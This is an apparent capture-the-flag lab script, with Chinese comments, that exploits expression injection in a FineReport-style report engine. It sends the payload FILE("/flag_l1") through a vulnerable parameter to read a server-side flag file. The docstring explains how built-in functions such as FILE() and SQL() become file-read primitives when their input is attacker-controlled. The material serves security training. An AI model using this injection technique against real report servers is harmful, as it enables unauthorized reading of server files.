"""L1 · 拿 flag：调用帆软风格的内置 FILE() 函数读文件

确认表达式会求值之后，下一步看看引擎给了哪些"能力"。
真实帆软的表达式引擎有一批内置函数，SQL()、FILE()、toXml() 等，
设计初衷是让报表能查库、读模板，但一旦参数可控，这些函数就变成了
攻击者的文件读取原语。

靶场在引擎里注册了 FILE(path)，直接读服务端的 flag 文件。

跑法：python3 02_file_read.py
"""

import sys

from _util import VULN, cell, find_flag, report

PAYLOAD = 'FILE("/flag_l1")'


def main():
    print("L1 · 用内置函数读文件\n")
    print("  参数: %s\n" % PAYLOAD)

    d = report(VULN, PAYLOAD)
    value = cell(d.get("rendered", ""))
    print("  注入单元格的计算结果: %s\n" % value)

    flag = find_flag(value)
    if not flag:
        print("[-] 没拿到 flag，看 rendered 里的报错信息判断卡在哪一步。",
              file=sys.stderr)
        return 1

    print("[+] L1 flag: %s" % flag)
    print("\n要点：这一步还没执行任何命令。只是调用了一个设计上就存在的文件函数。\n")
    return 0


if __name__ == "__main__":
    sys.exit(main())
